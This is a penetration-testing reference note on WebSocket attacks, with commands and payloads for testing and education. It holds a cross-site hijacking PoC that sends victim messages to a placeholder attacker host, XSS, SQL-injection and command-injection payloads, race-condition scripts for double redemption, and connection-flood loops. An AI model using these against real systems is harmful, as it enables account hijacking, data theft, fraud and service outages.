# WebSockets

#WebSockets #CSWSH #WebAppAttacks

## What is this?

WebSockets provide a **persistent, full-duplex** communication channel over a single TCP connection. Unlike HTTP (request → response → close), a WebSocket connection stays open — both sides can send messages at any time without a new request.

**Common uses:** live chat, real-time dashboards, trading platforms, multiplayer games, live notifications, collaborative tools.

Pairs with [[Web Attacks]], [[Cross-Site Scripting (XSS)]], [[CORS Misconfiguration]], [[CSRF Attacks]].

### The Handshake

WebSocket connections start as HTTP, then upgrade:

```text
Client → Server:
GET /chat HTTP/1.1
Host: target.com
Upgrade: websocket
Connection: Upgrade
Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==
Sec-WebSocket-Version: 13

Server → Client:
HTTP/1.1 101 Switching Protocols
Upgrade: websocket
Connection: Upgrade
Sec-WebSocket-Accept: s3pPLMBiTxaQ9kYGzzhZRbK+xOo=
```

After the `101 Switching Protocols` response, the connection is a WebSocket — HTTP is no longer in use. Messages are sent as **frames** (text or binary), not HTTP requests.

### Key Differences from HTTP

| | HTTP | WebSocket |
|---|---|---|
| Connection | New per request | Persistent |
| Direction | Client initiates | Both sides can send |
| State | Stateless | Stateful |
| Headers | Every request | Handshake only |
| Overhead | High | Low |
| URL scheme | `http://` / `https://` | `ws://` / `wss://` |

---

## Tools

| Tool | Purpose |
|---|---|
| [[Tools/Web/Burpsuite\|Burp Suite]] | WS history, Repeater, Intruder — intercept + fuzz + CSWSH testing |
| [`wscat`](https://github.com/websockets/wscat) | CLI WebSocket client — connect, send, receive |
| [`websocat`](https://github.com/vi/websocat) | Versatile WS client — scripting + fuzzing, pipe-friendly |
| [`WSSiP`](https://github.com/nccgroup/wssip) | WS proxy for intercept/modify |
| [`STEWS`](https://github.com/PalindromeLabs/STEWS) | WS security testing framework — fingerprint + vuln scan |
| `OWASP ZAP` | Active WebSocket scanning |
| Browser DevTools | Network tab → WS — inspect frames in real time |

---

## Intercepting WebSockets

### Burp Suite

Burp intercepts WebSocket traffic automatically.

- **WebSockets history:** Proxy tab → WebSockets history — all messages (both directions)
- **Intercept messages:** Proxy → Intercept → intercept WebSocket messages (enable in Intercept settings)
- **Repeater:** Right-click any WS message → Send to Repeater → modify and replay individual frames
- **Active Scan:** Burp Pro can scan WebSocket messages for injection vulns

### wscat (CLI WebSocket client)

```bash
# Install
npm install -g wscat

# Connect (unauthenticated)
wscat -c ws://target.com/chat

# Connect with auth header
wscat -c ws://target.com/chat -H "Authorization: Bearer <token>"

# Connect to WSS (TLS)
wscat -c wss://target.com/chat

# Send message after connecting
> {"action":"ping","data":"hello"}
```

### websocat (Kali alternative)

```bash
# Install (not in default apt — use cargo or a prebuilt release binary)
cargo install websocat
# or: wget https://github.com/vi/websocat/releases/latest/download/websocat.x86_64-unknown-linux-musl -O /usr/local/bin/websocat && chmod +x /usr/local/bin/websocat

# Connect
websocat ws://target.com/chat

# Send message from stdin
echo '{"action":"getUsers"}' | websocat ws://target.com/chat

# With cookie auth
websocat -H "Cookie: session=<value>" ws://target.com/chat
```

---

## Vulnerability Classes

### 1. Cross-Site WebSocket Hijacking (CSWSH)

The WebSocket handshake uses HTTP — if the server authenticates only via cookies and doesn't validate `Origin`, an attacker can initiate a WS connection from a malicious page using the victim's cookies.

**Check:**
```http
GET /ws HTTP/1.1
Origin: https://evil.com
Cookie: session=victim_cookie
```

If the server accepts connections from arbitrary origins → vulnerable.

> [!warning] **SameSite cookies blunt CSWSH — check before assuming it works.** CSWSH depends on the browser attaching the victim's session cookie to the *cross-site* handshake. Since Chrome 80 (2020) cookies default to **`SameSite=Lax`**, so a cross-site `new WebSocket()` **won't carry the cookie** unless it's explicitly `SameSite=None; Secure` (common for third-party/SSO widgets) — or the attacker page is **same-site** (e.g. a subdomain XSS). Inspect the session cookie's `SameSite` attribute first. Token-in-URL or `Sec-WebSocket-Protocol` auth isn't cookie-based, so it sidesteps SameSite entirely (see §3).

**PoC page hosted on attacker server:**

```html
<!-- evil.com/cswsh.html -->
<script>
var ws = new WebSocket('wss://target.com/chat');

ws.onopen = function() {
    // Send a message as the victim
    ws.send(JSON.stringify({"action": "getHistory"}));
};

ws.onmessage = function(event) {
    // Exfiltrate response to attacker
    fetch('https://<AttackerIP>/log?data=' + btoa(event.data));
};
</script>
```

**Test origin validation — try all variants:**

```bash
# Base test — arbitrary attacker origin
curl -i -N -H "Connection: Upgrade" -H "Upgrade: websocket" \
  -H "Sec-WebSocket-Version: 13" -H "Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==" \
  -H "Origin: https://evil.com" http://target.com/ws

# null origin (sandboxed iframe sends this — PoC page in [[Null Origin Attacks]])
curl -i -N ... -H "Origin: null" http://target.com/ws

# Subdomain of target (find XSS on any subdomain to exploit)
curl -i -N ... -H "Origin: https://sub.target.com" http://target.com/ws

# Suffix match bypass — register domain ending in target.com
curl -i -N ... -H "Origin: https://eviltarget.com" http://target.com/ws

# HTTP downgrade — server accepts http:// when served on https://
curl -i -N ... -H "Origin: http://target.com" http://target.com/ws

# If any of these return 101 → CSWSH possible from that origin context
```

---

### 2. Message Injection (XSS / SQLi / CMDi)

WebSocket messages are just data — the server processes them the same as form input. All standard injection attacks apply if the server doesn't sanitize.

**Identify the message format** — usually JSON, sometimes plain text or XML:

```json
{"action": "search", "query": "hello"}
{"message": "hello world"}
{"cmd": "status", "id": "1"}
```

**Test for XSS:**

```json
{"message": "<script>alert(1)</script>"}
{"message": "<img src=x onerror=alert(document.cookie)>"}
{"username": "admin<svg onload=alert(1)>"}
```

**Test for SQLi:**

```json
{"action": "getUser", "id": "1' OR '1'='1"}
{"action": "getUser", "id": "1; DROP TABLE users--"}
{"query": "' UNION SELECT null,username,password FROM users--"}
```

**Test for command injection:**

```json
{"cmd": "ping", "host": "127.0.0.1; id"}
{"filename": "report.pdf; whoami"}
```

**Test for SSTI:**

```json
{"template": "{{7*7}}"}
{"message": "${7*7}"}
```

---

### 3. Authentication & Authorization Flaws

WebSocket connections inherit the session from the HTTP handshake — but the server must still enforce authorization per message.

> [!note] **The browser `WebSocket()` API can't set request headers** — there's no way to add `Authorization` (only the CLI clients above can). So browser apps carry auth one of three ways, each with a catch: the **session cookie** (→ CSWSH if `Origin` is unchecked, but subject to SameSite), a **token in the URL** `wss://host/ws?token=…` (leaks into proxy/server logs, browser history, and `Referer`), or a token smuggled in the **`Sec-WebSocket-Protocol`** header. Always hunt for the token-in-URL pattern — it's the classic WebSocket auth leak.

**Common issues:**

- Session established during handshake, but no re-validation on each message
- User A can request data for User B by changing an ID in the message
- Privilege escalation by adding `"role":"admin"` or `"isAdmin":true` to messages
- No token/auth required for the WS endpoint at all

**Test:**

```bash
# Connect as low-priv user, send admin-only action
wscat -c ws://target.com/chat -H "Cookie: session=<low_priv_session>"
> {"action": "getAdminPanel"}
> {"action": "deleteUser", "userId": "2"}
> {"action": "getUser", "userId": "1"}   # IDOR — try other user IDs
```

---

### 4. Information Disclosure

Servers sometimes send sensitive data in WS messages that shouldn't reach the client.

```bash
# Connect and observe all server-initiated messages
wscat -c ws://target.com/dashboard -H "Cookie: session=<token>"
# Watch for: other users' data, internal IPs, stack traces, admin data in broadcasts
```

---

### 5. Race Conditions

WebSockets allow sending multiple messages without waiting for a response — useful for racing state-changing operations the server processes sequentially.

```javascript
// PoC — race two operations: transfer funds then immediately cancel
// Both messages sent before server processes first
var ws = new WebSocket('wss://target.com/api');
ws.onopen = function() {
    ws.send(JSON.stringify({"action": "transfer", "amount": 1000, "to": "attacker_account"}));
    ws.send(JSON.stringify({"action": "cancel_last_transfer"}));
    // If server processes these out of order or both succeed → double-spend / bypass
};
```

```python
# Python race — send messages simultaneously from multiple threads
import websocket, threading, json

TARGET = "wss://target.com/api"
COOKIE = "session=<value>"

def send_msg(msg):
    ws = websocket.create_connection(TARGET, cookie=COOKIE)
    ws.send(json.dumps(msg))
    print(ws.recv())
    ws.close()

msgs = [
    {"action": "redeem_coupon", "code": "SAVE50"},
    {"action": "redeem_coupon", "code": "SAVE50"},   # same coupon twice
]
threads = [threading.Thread(target=send_msg, args=(m,)) for m in msgs]
for t in threads: t.start()
for t in threads: t.join()
```

> [!tip] Race condition candidates: coupon/promo redemption, vote/like actions, balance transfers, inventory claims. If the server checks a state before writing (check-then-act), the WS race window is the time between the two operations.

---

### 6. Protocol Downgrade (`wss://` → `ws://`)

If the app uses `wss://` (encrypted) but the server also accepts `ws://` (plaintext), traffic can be intercepted on the network.

```bash
# Test if server accepts plaintext WebSocket
wscat -c ws://target.com/chat       # instead of wss://
websocat ws://target.com/chat

# In Burp — intercept the upgrade request and change scheme:
# Original: GET /chat HTTP/1.1  (connecting to wss://)
# Modify: downgrade to ws:// port 80 in Burp's target tab
# Or: set up Burp to listen on 80 and redirect to target's ws port

# Check if TLS is actually enforced:
curl -i -N -H "Connection: Upgrade" -H "Upgrade: websocket" \
  -H "Sec-WebSocket-Version: 13" -H "Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==" \
  http://target.com/chat   # plain HTTP
# 101 response → plaintext WS accepted → traffic readable on network
```

> [!note] Mixed content scenarios: if a page is served over HTTPS but loads `ws://` (not `wss://`), modern browsers block it. But native apps, IoT devices, and API clients may not enforce TLS on WS connections.

---

### 7. Denial of Service / Resource Exhaustion

WebSocket connections are persistent — servers may not limit:

```bash
# Open many connections
for i in $(seq 1 100); do
    wscat -c ws://target.com/chat &
done

# Send oversized messages
python3 -c "print('A'*1000000)" | websocat ws://target.com/chat

# Rapid message flood
while true; do echo '{"msg":"x"}' | websocat ws://target.com/chat; done
```

---

### 8. WebSocket Smuggling (HTTP Upgrade Abuse)

Some reverse proxies (nginx, HAProxy) can be tricked into upgrading a non-WebSocket request, allowing smuggling of HTTP requests through the WS tunnel to bypass access controls.

**The mechanism:** the front-end proxy sees a valid-looking `Upgrade: websocket` handshake and starts blindly tunnelling raw bytes to the back-end — but the back-end either rejects the upgrade (while the proxy keeps the tunnel open) or frames differently. You then pipe raw HTTP requests to **internal-only paths** through the "WebSocket" channel, past the proxy's path allow-list / auth.

```bash
# If a /ws path is whitelisted through a proxy, try tunnelling HTTP to a blocked path
# No single standard tool — craft the upgrade + smuggled request by hand in Burp,
# or script it over a raw socket (send the Upgrade, then raw HTTP to /admin over the tunnel)
```

> [!note] The same "proxy blindly tunnels an upgrade" class exists for **`Upgrade: h2c`** — there *is* a tool for that one ([[Tools/Web/h2csmuggler|h2csmuggler]]); the full desync family (CL.TE/TE.CL/CL.0/H2) is in [[Techniques/HTTP Request Smuggling|HTTP Request Smuggling]].

---

## Testing Methodology

```bash
1. Identify WS endpoints
   - Burp WebSockets history during normal app usage
   - Search JS files for ws:// or wss://
   - Check Network tab in browser DevTools (WS filter)

2. Analyze message format
   - JSON? XML? Plain text? Binary?
   - Understand action/command structure
   - Map all actions the client can send

3. Test CSWSH
   - Change Origin header during handshake
   - If accepted → build PoC page

4. Fuzz each message field
   - XSS payloads
   - SQLi payloads
   - Command injection
   - SSTI detection strings ({{7*7}}, ${7*7})

5. Authorization testing
   - Replay messages with different session cookies
   - Change user IDs / resource IDs in messages (IDOR)
   - Send admin-only actions from low-priv session

6. Observe server-initiated messages
   - Connect and wait — does server broadcast sensitive data?
   - Broadcast to all connected clients?
```

---

## Burp Workflow

```bash
1. Browse the app normally with Burp running
2. Proxy → WebSockets history → review captured frames
3. Right-click a message → Send to Repeater
4. Modify payload → Send → check response
5. For CSWSH: Proxy → HTTP history → find the WS upgrade request
   → Send to Repeater → change Origin → resend → check if 101 returned
```

---

## Finding WS Endpoints in JS

```bash
# Download all JS files and search
curl -s http://target.com/app.js | grep -oE 'ws[s]?://[^"'\'']+'
curl -s http://target.com/app.js | grep -iE 'new WebSocket|WebSocket\('

# In browser DevTools: use the Network tab → "WS" filter (WebSockets do NOT appear
# in the Resource Timing API, so performance.getEntries() won't list them).
# To log every WS the page opens, hook the constructor before the app runs:
const _WS = window.WebSocket;
window.WebSocket = function(url, ...a){ console.log('[WS]', url); return new _WS(url, ...a); };
```

---

## Quick Reference

| Goal | Payload / Command |
|---|---|
| Connect (CLI) | `wscat -c ws://target.com/chat -H "Cookie: session=<token>"` |
| Send message from stdin | `echo '{"action":"getUsers"}' \| websocat ws://target.com/chat` |
| Test CSWSH (arbitrary origin) | `curl -i -N -H "Connection: Upgrade" -H "Upgrade: websocket" -H "Sec-WebSocket-Version: 13" -H "Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==" -H "Origin: https://evil.com" http://target.com/ws` |
| CSWSH PoC | `var ws = new WebSocket('wss://target.com/chat'); ws.onmessage = e => fetch('http://ATTACKER_IP/log?data='+btoa(e.data));` |
| XSS in message | `{"message": "<img src=x onerror=alert(document.cookie)>"}` |
| SQLi in message | `{"action": "getUser", "id": "1' OR '1'='1"}` |
| Command injection in message | `{"cmd": "ping", "host": "127.0.0.1; id"}` |
| SSTI probe in message | `{"template": "{{7*7}}"}` |
| IDOR / auth bypass | Replay with low-priv session, send `{"action": "getUser", "userId": "1"}` |
| Race condition (redeem twice) | Send identical WS messages from parallel threads (see Python race snippet) |
| Protocol downgrade test | `wscat -c ws://target.com/chat` (instead of `wss://`) — 101 response = plaintext accepted |
| Find WS endpoints in JS | `curl -s http://target.com/app.js \| grep -oE 'ws[s]?://[^"'\'']+'` |
| Hook WebSocket constructor (browser) | `window.WebSocket = function(url,...a){console.log('[WS]',url); return new _WS(url,...a);}` |

---

*Created: 2026-02-27*
*Updated: 2026-11-06*
*Model: claude-opus-4-8*